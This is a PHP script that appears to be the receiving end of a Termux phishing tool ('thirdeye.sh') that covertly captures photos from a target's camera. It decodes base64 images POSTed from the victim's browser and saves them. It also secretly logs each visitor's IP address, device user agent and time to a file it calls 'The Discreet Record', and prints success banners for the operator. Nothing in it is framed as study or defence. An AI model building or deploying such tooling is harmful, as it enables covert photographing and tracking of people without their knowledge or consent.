<?php
// --- PHP Script to receive and save images from the target ---

// --- Color Codes for Termux Console Logging ---
$GREEN = "\033[0;32m";
$RED = "\033[0;31m";
$YELLOW = "\033[0;33m";
$NC = "\033[0m"; // No Color

// Always write into the tool's local images/ folder during capture
$saveDir = __DIR__ . '/images';
if (!is_dir($saveDir)) {
    mkdir($saveDir, 0775, true);
}

// 1. Get client IP and current time
$client_ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown IP';
$capture_time = date('Y-m-d H:i:s');
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown Device';

// Check if image data was sent via POST request
if (isset($_POST['image_data'])) {
    // Process Base64 image data
    $imageData = $_POST['image_data'];
    $imageData = str_replace('data:image/png;base64,', '', $imageData);
    $imageData = str_replace(' ', '+', $imageData);
    $imageBinary = base64_decode($imageData);

    // Create a unique file path inside ./images/
    $baseName = 'image_' . time() . '_' . uniqid() . '.png';
    $filePath = $saveDir . '/' . $baseName;

    // 4. Save the file
    if ($imageBinary !== false && file_put_contents($filePath, $imageBinary) !== false) {
        // --- BLOCK 1: Save IP Log to a File (The Discreet Record) ---
        $log_data = "[IP RECORD] Time: $capture_time | IP: $client_ip | Device: $user_agent | File: $filePath\n";
        file_put_contents(__DIR__ . "/ip_logs.txt", $log_data, FILE_APPEND);

        // Append session capture record for thirdeye.sh reporting
        file_put_contents(
            __DIR__ . '/.session_captures.log',
            $capture_time . "\t" . $filePath . "\n",
            FILE_APPEND | LOCK_EX
        );

        // --- BLOCK 2: Visual Feedback Message ---
        echo "\n" .
             $GREEN . "✨=====================================================✨" . $NC . "\n" .
             $GREEN . "  [SUCCESS] IMAGE RECEIVED! Time: " . $capture_time . " (File: " . $filePath . ")" . $NC . "\n" .
             $GREEN . "  [LOGS] IP saved to ip_logs.txt" . $NC . "\n" .
             $GREEN . "✨=====================================================✨" . $NC . "\n";
    } else {
        echo "\n" . $RED . "[❌ ERROR] Could not save the image file from IP: " . $client_ip . $NC . "\n";
    }
} else {
    // Log initial access even if no image data received
    $log_data = "[IP ACCESS] Time: $capture_time | IP: $client_ip | Device: $user_agent\n";
    file_put_contents(__DIR__ . "/ip_logs.txt", $log_data, FILE_APPEND);

    echo "\n" . $RED . "[❌ ERROR] Initial access logged, but no image data received from IP: " . $client_ip . $NC . "\n";
}
